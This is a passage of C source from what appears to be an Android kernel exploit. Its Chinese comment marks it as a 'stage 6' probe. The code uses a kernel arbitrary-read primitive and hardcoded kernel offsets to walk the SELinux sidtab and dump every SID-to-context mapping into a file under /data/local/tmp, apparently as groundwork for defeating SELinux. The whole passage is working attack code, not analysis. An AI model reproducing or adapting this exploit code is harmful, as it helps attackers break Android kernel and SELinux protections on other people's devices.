        /* ---------- 阶段 6 探针：枚举 sidtab（SID → context 字符串），写 /data/local/tmp/sidmap.txt ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0;
          noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          if (taskp < 0xffffffc000000000ULL) return 21;
          uint64_t htab = 0;
          if (noh_kread(hfd, (uintptr_t)(g_text + 0x03105f78ULL), &htab, 8) != 8 || htab < 0xffffffc000000000ULL) {
            LOG("[-] sidtab htab bad %016llx", (unsigned long long)htab);
            return 22;
          }
          LOG("[*] sidtab htab=%016llx", (unsigned long long)htab);
          int nfound = 0;
          FILE *sm = fopen("/data/local/tmp/sidmap.txt", "w");
          for (int b = 0; b < 128; b++) {
            uint64_t node = 0;
            if (noh_kread(hfd, (uintptr_t)(htab + (uint64_t)b * 8), &node, 8) != 8) continue;
            int guard = 0;
            while (node >= 0xffffffc000000000ULL && guard++ < 8000) {
              uint64_t nd[11];
              memset(nd, 0, sizeof(nd));
              if (noh_kread(hfd, (uintptr_t)node, nd, 0x58) != 0x58) break;
              unsigned sid = (unsigned)(nd[0] & 0xffffffffULL);
              unsigned hi = (unsigned)((nd[0] >> 32) & 0xffffffffULL);
              uint64_t sp = nd[9];
              uint64_t next = nd[10];
              char s[64];
              memset(s, 0, sizeof(s));
              if (sp >= 0xffffffc000000000ULL) noh_kread(hfd, (uintptr_t)sp, s, 63);
              if (sm) fprintf(sm, "%u\t%u\t%s\n", sid, hi, s);
              nfound++;
              node = next;
            }
          }
          if (sm) fclose(sm);
          LOG("[*] sidtab dump done: %d nodes", nfound);
          return 250;
        }
